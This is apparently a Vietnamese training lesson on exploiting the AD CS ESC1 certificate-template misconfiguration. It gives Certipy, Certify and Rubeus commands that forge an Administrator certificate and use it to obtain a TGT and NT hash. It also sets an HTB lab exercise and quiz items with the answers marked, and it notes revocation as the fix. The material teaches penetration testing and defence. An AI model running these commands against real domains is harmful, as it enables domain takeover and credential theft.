# 2. ADCS — ESC1

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu và khai thác ESC1 — template chứng chỉ cho phép người xin tự chọn danh tính — để lấy chứng chỉ "là Administrator" rồi dùng nó xin TGT.

</div>

## Hiểu: cơ chế ESC1

Nhắc lại ba điều kiện từ [bài nền tảng](/ad-nangcao/adcs-nen-tang#nhan-dien-esc1-trong-ket-qua):

1. Template cho **client authentication** (chứng chỉ dùng để đăng nhập).
2. Có cờ **`ENROLLEE_SUPPLIES_SUBJECT`** — người xin *tự điền* chủ thể (Subject Alternative Name, SAN).
3. **Domain Users** được phép enroll.

Vấn đề nằm ở sự kết hợp. Bình thường, CA quyết định chứng chỉ ghi tên ai. Nhưng với `ENROLLEE_SUPPLIES_SUBJECT`, *bạn* khai. Nếu bạn khai SAN là `administrator@corp.local`, CA cấp cho bạn một chứng chỉ nói "người cầm chứng chỉ này là administrator". Vì template cho phép client auth, bạn mang chứng chỉ đó đi xin TGT với tư cách Administrator.

Nói ngắn: **ESC1 = CA cho bạn tự khai mình là bất kỳ ai, rồi cấp cho bạn giấy chứng minh điều đó.**

## Làm: khai thác với Certipy

Giả sử `certipy find` đã chỉ ra template `VulnTemplate` dính ESC1 trên CA `CORP-CA`.

### Bước 1 — Xin chứng chỉ, tự khai là Administrator

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'VulnTemplate' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500'
```

Giải thích các cờ quyết định:
- `-template 'VulnTemplate'` — template dính ESC1.
- `-ca 'CORP-CA'` — CA sẽ ký.
- `-upn 'administrator@corp.local'` — **danh tính bạn muốn mạo nhận** (điền vào SAN). Đây là phần lạm dụng `ENROLLEE_SUPPLIES_SUBJECT`.
- `-sid 'S-1-5-21-...-500'` — SID của nạn nhân. Các bản vá gần đây (liên quan CVE-2022-26931/26923) khiến chứng chỉ cần khớp cả SID, nên Certipy v5 thêm cờ này. Lấy SID của administrator bằng `certipy account ... read` hoặc từ bước liệt kê.

Certipy lưu ra `administrator.pfx` — chứng chỉ mạo danh Administrator.

::: tip Lấy SID của nạn nhân
```bash
certipy account -u 'attacker@corp.local' -p 'Passw0rd!' -dc-ip '10.0.0.100' -user 'administrator' read
```
hoặc đọc từ kết quả liệt kê LDAP/BloodHound.
:::

### Bước 2 — Dùng chứng chỉ để xác thực (lấy TGT + NT hash)

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

Certipy dùng chứng chỉ để làm PKINIT, trả về:
- Một **TGT** (lưu thành `administrator.ccache`) — dùng ngay để chạy công cụ với tư cách Administrator.
- **NT hash** của Administrator (phần sau của cặp `aad3b...:<nthash>`) — dùng để pass-the-hash.

```bash
export KRB5CCNAME=administrator.ccache
# giờ chạy công cụ bằng vé Administrator, ví dụ:
certipy ... -k   # hoặc nxc/secretsdump với -k
```

Có TGT/hash của Administrator, bạn kiểm soát domain.

::: info Trên Windows: Certify + Rubeus
Nếu đứng từ máy Windows, chuỗi tương đương là Certify (xin cert) + Rubeus (dùng cert xin TGT):
```powershell
Certify.exe request /ca:CA.CORP.LOCAL\CORP-CA /template:VulnTemplate /altname:administrator
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /ptt
```
:::

## Vì sao ESC1 nguy hiểm đặc biệt

- **Leo thẳng từ Domain User lên Domain Admin** chỉ bằng một cấu hình template sai — không cần crack gì.
- **Persistence bền:** chứng chỉ dùng được cho tới khi hết hạn (thường *nhiều năm*), **kể cả sau khi đổi mật khẩu Administrator**. Thu hồi (revoke) là cách duy nhất, mà ít ai nghĩ tới.

## Chứng minh (Windows thật)

Trên máy HTB có ADCS (vd **EscapeTwo** đi theo chuỗi MSSQL → ADCS ESC1/ESC4), chạy chuỗi `certipy find → req → auth`. Trả lời:

**Câu hỏi vì sao:** Vì sao đổi mật khẩu Administrator *không* vô hiệu hóa được chứng chỉ bạn vừa lấy?

::: details Đáp án
Vì chứng chỉ chứng minh danh tính dựa trên *chữ ký của CA*, không dựa trên mật khẩu hiện tại của nạn nhân. Khi CA đã ký "người cầm giấy này là Administrator", giấy đó hợp lệ cho tới khi hết hạn hoặc bị thu hồi (revoke) — độc lập hoàn toàn với mật khẩu. Đây là lý do khắc phục ADCS phải *thu hồi chứng chỉ bị lạm dụng*, chứ reset mật khẩu là không đủ.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Ba điều kiện của ESC1 là gì?</p>
<ul class="mcq-opts">
<li data-correct="true">Client-auth + <code>ENROLLEE_SUPPLIES_SUBJECT</code> + Domain Users enroll được</li>
<li>CA offline + mật khẩu yếu + RC4</li>
<li>Domain Admin + SMB signing tắt + LLMNR</li>
<li>Web Enrollment + NTLM + EPA tắt</li>
</ul>
<div class="mcq-exp">

Thiếu một trong ba thì không tự khai danh tính rồi dùng chứng chỉ để đăng nhập được. (Điều kiện cuối cùng là của ESC8.)

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Trong <code>certipy req</code>, cờ <code>-upn</code> và <code>-sid</code> để làm gì?</p>
<ul class="mcq-opts">
<li>Chỉ định CA và template</li>
<li data-correct="true"><code>-upn</code> khai danh tính muốn mạo nhận; <code>-sid</code> gắn SID nạn nhân (cần cho bản đã vá CVE-2022-26931/26923)</li>
<li>Đặt mật khẩu cho chứng chỉ</li>
<li>Chọn thuật toán mã hóa</li>
</ul>
<div class="mcq-exp">

Thiếu `-sid`, chứng chỉ có thể không được DC chấp nhận để xác thực trên AD đã vá.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao reset mật khẩu Administrator KHÔNG vô hiệu hóa chứng chỉ vừa lấy?</p>
<ul class="mcq-opts">
<li>Vì chứng chỉ chứa mật khẩu mới</li>
<li>Vì reset mật khẩu không hoạt động trên AD</li>
<li data-correct="true">Vì chứng chỉ dựa trên chữ ký CA, độc lập với mật khẩu — chỉ hết hạn/thu hồi mới vô hiệu</li>
<li>Vì chứng chỉ tự cập nhật mật khẩu</li>
</ul>
<div class="mcq-exp">

Khắc phục ADCS phải *thu hồi* chứng chỉ bị lạm dụng; reset mật khẩu là không đủ.

</div>
</div>

→ Tiếp theo: [3. ADCS — ESC8 (relay)](/ad-nangcao/adcs-esc8)
